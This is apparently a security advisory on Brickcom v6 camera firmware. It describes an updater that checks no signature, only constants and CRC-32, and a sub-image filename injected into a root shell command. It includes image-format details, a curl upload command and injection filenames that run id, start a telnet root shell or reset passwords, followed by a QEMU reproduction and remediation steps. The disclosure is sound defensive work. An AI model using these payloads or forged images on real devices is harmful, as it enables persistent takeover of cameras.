# Brickcom v6 Series Cameras — Firmware update has no signature verification (magic + CRC-32 only), and the image-controlled sub-image filename is passed to `system()` as root

| Field | Value |
|---|---|
| CVE ID | Pending (reserved) |
| CWE | CWE-347 (Improper Verification of Cryptographic Signature); also CWE-345 (Insufficient Verification of Data Authenticity), CWE-78 (OS Command Injection) |
| CVSS 3.1 | 9.1 `CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:C/C:H/I:H/A:H` (web admin credentials required; 7.2 with `S:U`) |
| Affected firmware | `FW_Brickcom.img` (v3.7.0.37R build 1, 2018-06-26; GM813x platform, ARMv5TE/uClibc) |
| SHA-256 | `bc6e4cee983eacaf5a3de2bf2124f981dd5f1fb8be26f4f9349c3b5564c5cba8` |
| Vendor | Brickcom |
| Firmware ID | B06-04 |
| Report date | 2026-12-29 |

## CVE Submission Summary
Confirmed: the Brickcom v6 camera firmware updater performs no cryptographic signature verification, relying solely on public constants and CRC-32 checksums. In addition, an unvalidated sub-image `filename` field is interpolated into a shell command executed via `system()` as root. Full-system QEMU emulation confirmed that attacker-forged and tampered vendor images pass all checks and execute injected commands with root privileges.

- **Affected Product & Firmware**: Brickcom v6 Series Cameras (GM813x platform), firmware v3.7.0.37R build 1 (`FW_Brickcom.img`, SHA-256 `bc6e4cee983eacaf5a3de2bf2124f981dd5f1fb8be26f4f9349c3b5564c5cba8`).
- **Vulnerability Type & CWE**: CWE-347 (Improper Verification of Cryptographic Signature); also CWE-345 and CWE-78 (OS Command Injection). CVSS 3.1: 9.1 (`CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:C/C:H/I:H/A:H`).
- **Vulnerable Component / Function**: `lib/libfwupgrade.so` `fw_upgrade` (@0x23BC), `take_sub_file_from_fw` (@0x148C), and `deal_extraction_file` (@0x1F78), reached via `fwupgrade` CLI or `upgradeFirmware.cgi`.
- **Attack Vector & Preconditions**: Authenticated web admin upload (`POST /cgi-bin/upgradeFirmware.cgi`) or root CLI access; no vendor signing key or secret required.
- **Confirmed Impact**: Arbitrary command execution as root during upgrade and unauthorized reflashing of kernel, rootfs, and boot area (`mtd0`), enabling persistent device compromise.

## Summary
The firmware update path of Brickcom v6 series cameras is implemented in `lib/libfwupgrade.so`
(`fw_upgrade` @0x23BC). Before an image is written to flash, the updater only checks a constant
magic value, constant brand/customisation codes, two hardware size bytes and plain CRC-32 values over
the file and its sub-images. There is no signature, no vendor key, no MAC and no version check
anywhere in the image format or in the updater, so anyone can build an image - or modify the vendor
image - and recompute the CRCs. In addition, two fields of every sub-image header are trusted without
any validation: `image_type` selects the flash target (including `mtd0`, the boot area) and `filename`
is used to build `/tmp/<filename>`, which is later pasted into a shell command through `sprintf`
and executed with `system()` as root. An attacker with access to the authenticated web upload
(`POST /cgi-bin/upgradeFirmware.cgi`) or to the CLI `fwupgrade` therefore reflashes kernel, rootfs
and boot area with arbitrary content and executes arbitrary commands as root during the upgrade.
Dynamic verification in full-system QEMU confirmed that forged and CRC-recomputed vendor images pass
every check and execute the injected shell command as root.

## Vulnerability Details
**Update flow.** Web UI: `web/html/firmware_upgrade_config.html:313` posts a `multipart/form-data`
form with the file field `file` to `cgi-bin/upgradeFirmware.cgi` (handled inside
`camera_bin/bin/mini_httpd`, which imports `pl_upgradeFirmware`; per the original analysis
`libsdapi.so` then sends message 0x8C to `adminmngr`, which imports `fw_upgrade`). CLI:
`camera_bin/bin/fwupgrade <file>` calls the same `lib/libfwupgrade.so:fw_upgrade`. `fw_upgrade` does
everything in one process: check → extract every sub-image to `/tmp/<filename>` → `unlink` the
uploaded file (0x2818) → for each sub-image `deal_extraction_file` (0x297C) → `unlink` (0x29A0).

**Image format.** 60-byte main header (`magic` 0x78EB0738, `brand`, `customized_code`,
`hardware_id`, `extend_info`, `fw_version[32]`, `imagesz` @0x34, `crc32` @0x38) followed by
sub-images of a 44-byte header (`image_type`, `imagesz`, `crc32`, `filename[32]`), data and one 0xFF
separator byte. `poc/make_poc.py parse` re-computes every CRC of the vendor image and they all match
(`0x567055F3`, `0x443895B6`, `0xC25591B5`, `0x1DC4F25E`, `0xBE9CA5D2`); the algorithm is the plain
zlib `crc32` that the library imports.

**1. The complete "verification".** `fw_upgrade` calls `check_magic_id` (0x2500; constant
`0X78EB0738`, skipped when `brand == 0`), `check_main_crc` (0x2538), `check_brand_id` (0x257C;
constant `0x00010001`, skipped when 0xFFFFFFFF), `check_customized_code` (0x25C0; `0x00010000`),
`check_memory_size` (0x2638; low byte of `hardware_id`) and `check_flash_size` (0x266C; high byte).
`check_main_crc` @0x10C0 zeroes the CRC field in a copy of the header and runs `crc32` over the whole
mapped file (0x110C). The library imports no cryptographic function at all (`readelf -r`:
`fopen/fwrite/mmap/sprintf/system/crc32/xstrtoi/...` only).

![image](image/1.png)

**2. Sub-image extraction trusts the filename.** `take_sub_file_from_fw` @0x148C verifies the
sub-image CRC-32 (`check_sub_crc` @0x140C, same zero-and-crc32 scheme) and then builds the output
path with `sprintf(name, "/tmp/%s", header->filename)` (0x15A0, format string at 0x3058) and
`fopen(name, "w")` (0x15B8). No character of the 32-byte `filename` field is validated.

![image](image/2.png)

**3. Flash step: `sprintf` + `system()` as root.** `deal_extraction_file` @0x1F78 receives
`image_type` and the `/tmp/<filename>` path and, depending on the type, runs through `system@plt`
(0xB00): type 1 → `flash_eraseall /dev/mtd1` + `nandwrite -p /dev/mtd1 %s; sync` when
`strcmp(profile+0x230, "GM8287") == 0` (0x1FDC), and `flashcp -v %s -n %d -s %d /dev/mtd1`
(0x2038) otherwise; 0x10000001 → `/dev/mtd2`
(rootfs, same two variants, `flashcp` format string at 0x3308); **0x30000001 → `/dev/mtd0` (boot area)**; 0x60000001 → `rm /data/*.cab`
+ `cp %s /data/Activex.cab`; 0x50000001 → `cp %s /data/Activex.cfg`; 0x70000001 → the routine at
0x1828 (`mtd_program`) on `/dev/mtd5`. In every `%s` case the attacker-controlled filename is part of
a shell command, so a filename such as `a;id>pwned;#` (12 bytes; it must stay one path component
below `/tmp`, since a `/` inside the injected part makes `fopen` at 0x15B8 fail and rejects the image)
ends the vendor command at `;` and appends an arbitrary command - up to 31 bytes in
total (e.g. `a;telnetd -p1337 -l sh;#`, `a;echo a:a|chpasswd;#`).

![image](image/3.png)

**Related weaknesses in the same image** (static): no version comparison and no anti-rollback
(`fw_version` is only printed); `etc/inittab:12` respawns `/bin/sh` on `ttyS0`; `etc/passwd:1` holds a
second UID 0 account `bR1Ckc0MLpCa3` with an unknown MD5-crypt hash and `etc/shadow:1` has `root::…` (empty hash).

## Proof of Concept
`poc/make_poc.py` (standard library only) builds three images; no vendor secret is needed:

| File | Built with | Content |
|---|---|---|
| `poc_fw.img` (2153 B) | `forge` | attacker-made main header with the public constants and a 2 KiB type-1 sub-image, `filename` = `a;id>pwned;#`, both CRC-32 values computed |
| `poc_badcrc.img` | `break` | the same image with one payload byte flipped after the CRC was computed (negative control) |
| `vendor_tampered.img` (18,052,801 B) | `tamper` | the vendor image with kernel payload byte @0x2988F7 inverted and the kernel sub-image `filename` changed from `uImage_kernel` to `a;id>pwned;#`; sub CRC and main CRC re-computed (21 bytes differ from the vendor file) |

Steps on the device (web entry, requires the admin account; form target from `firmware_upgrade_config.html:313`):
`curl -u admin:<password> -F "file=@poc_fw.img" http://<camera>/cgi-bin/upgradeFirmware.cgi`. CLI entry (root shell):
`fwupgrade /tmp/poc_fw.img`. The complete QEMU reproduction is described in `## Emulation Verification`; commands are in `poc/README.md`.

## Impact
An attacker who can authenticate to the camera's web interface (or has any shell on it) installs
arbitrary firmware: kernel, root filesystem and boot area are written from attacker-supplied bytes
without any vendor authorisation, giving full and persistent control of the device. Independently of
what is flashed, the sub-image `filename` yields arbitrary command execution as root during the
upgrade (e.g. enabling a root shell or changing accounts), and old or customised images are accepted
without any rollback protection.

## Suggested Remediation
1. Sign the upgrade image (e.g. RSA/ECDSA over a digest of the main header and all sub-images) and
   verify the signature in `fw_upgrade` against a vendor public key stored outside the updatable
   area, before any extraction or flash write; reject the image on failure.
2. Validate the sub-image header: restrict `image_type` to the expected set per product, reject
   boot-loader updates unless explicitly intended, and copy `filename` into a fixed-name temporary
   file instead of building shell commands with it; replace `system()` by `execve` with an argument
   array.
3. Add a monotonic version/anti-rollback check and remove the serial root shell (`inittab:12`) and
   the second UID 0 account.

## Emulation Verification
**Level: full-system QEMU** (`qemu-system-arm` 10.2.1, Debian `vmlinuz-6.1.0-50-armmp`, the vendor rootfs
packed as the initramfs with `rdinit=/lab-init`, which loads the virtio modules and then `exec`s the unmodified
vendor `/squashfs_init`). The vendor system boots to `adminmngr` (PID 179), `mini_httpd` (PID 193) and `telnetd`;
the test script `/lab/poc.sh` runs as root next to it. Vendor ELF files are byte-identical to the extracted rootfs
(`initramfs.inputs.sha256`).

```
qemu-system-arm -name B06-04-poc -no-user-config -nodefaults -M virt,highmem=off -cpu cortex-a15 \
  -accel tcg -smp 1 -m 768M -no-reboot -display none -monitor none \
  -kernel ~/datasets/kernels/arm_virt/vmlinuz-6.1.0-50-armmp -initrd <work>/lab/root.cpio \
  -append 'console=ttyAMA0,115200 earlycon=pl011,0x9000000 rdinit=/lab-init panic=-1 loglevel=7' \
  -netdev user,id=n0,restrict=on,ipv6=off,net=192.168.1.0/24,hostfwd=tcp:127.0.0.1:<port>-192.168.1.245:80 \
  -device virtio-net-device,netdev=n0,mac=52:54:00:06:04:01 -device virtio-serial-device \
  -chardev file,id=obs,path=<run>/guest.log -device virtserialport,chardev=obs,name=lab.stats
```

Guest transcript (`emulation_evidence/poc_fullsystem/transcript.txt`, blank lines removed). The
`system() ->` lines are written by wrapper scripts that log the argv of the flash tool and then
exec the vendor tool:

```
$ fwupgrade /tmp/poc_badcrc.img          # [1] control, CRC not fixed
Check Magic ID
CRC Error
$ fwupgrade /tmp/poc_fw.img               # [2] attacker-built image, CRC-32 re-computed
Check Magic ID
Check Brand ID
Check CUSTOMIZED CODE
Check Memory Size:0x00000000
Check Flash  Size:0x00000005
Skip check memory size
image_type:0X00000001
imagesz:0X0000082C
file name:a;id>pwned;#
Check sum:0X9CDCC07C
CRC check :passed
File Path:/tmp/a;id>pwned;#
Start Offset:0x868
File Length:0x800
Image Type:0x1
system() -> flashcp -v /tmp/a            # shell command cut at ';' by the injected filename
-rw-r--r--    1 bR1Ckc0M root            33 Dec 28 22:33 /tmp/pwned
uid=0(bR1Ckc0MLpCa3) gid=0(root)         # result of the injected "id>pwned", executed as root
```

![image](image/4_emulation.png)

The tampered vendor image is accepted as well: four times `CRC check :passed` (kernel `0XF19CC055`,
CAB, cfg, rootfs `0XBE9CA5D2`), then `system() -> flashcp -v /tmp/a` and
`system() -> flashcp -v /tmp/rootfs.img -n 4 -s 4 /dev/mtd2`, and `/tmp/pwned` again contains
`uid=0(bR1Ckc0MLpCa3) gid=0(root)`. In the same VM, `mini_httpd` answered
`401 Unauthorized` to unauthenticated `GET /`, `GET /firmware_upgrade_config.html` and `GET`/`POST`
`/upgradeFirmware.cgi` requests, confirming that web access requires authentication. The serial console
is recorded in `console.log`; the transcript arrived on the virtio-serial port.

![image](image/5_emulation.png)

| Claim | Static | Dynamic |
|---|---|---|
| Only magic/brand/custom/size constants + CRC-32 are checked, no signature | confirmed (image 1, `readelf -r`) | confirmed: attacker image and tampered vendor image pass all checks |
| `filename` is not filtered and reaches `system()` | confirmed (images 2, 3) | confirmed: `flashcp -v /tmp/a` was started, injected `id` ran as uid 0 |
| `image_type` selects the flash target | confirmed for `mtd0`–`mtd2`, `mtd5` and `/data` (image 3) | confirmed for types 1 and 0x10000001 (`mtd1` and `mtd2` `flashcp` commands issued) |
| Web entry needs authentication | form + CGI name confirmed | confirmed: `mini_httpd` returned `401 Unauthorized` without credentials |

## References
- Firmware URL: https://www.brickcom.com/resource/Documents/Firmware/FW_and_FW_Release_Note/FW_Brickcom.img
- Firmware ID: B06-04
- Evidence: `emulation_evidence/poc_fullsystem/` (transcript, HTTP probes, QEMU command, listings); `poc/` (image tool)
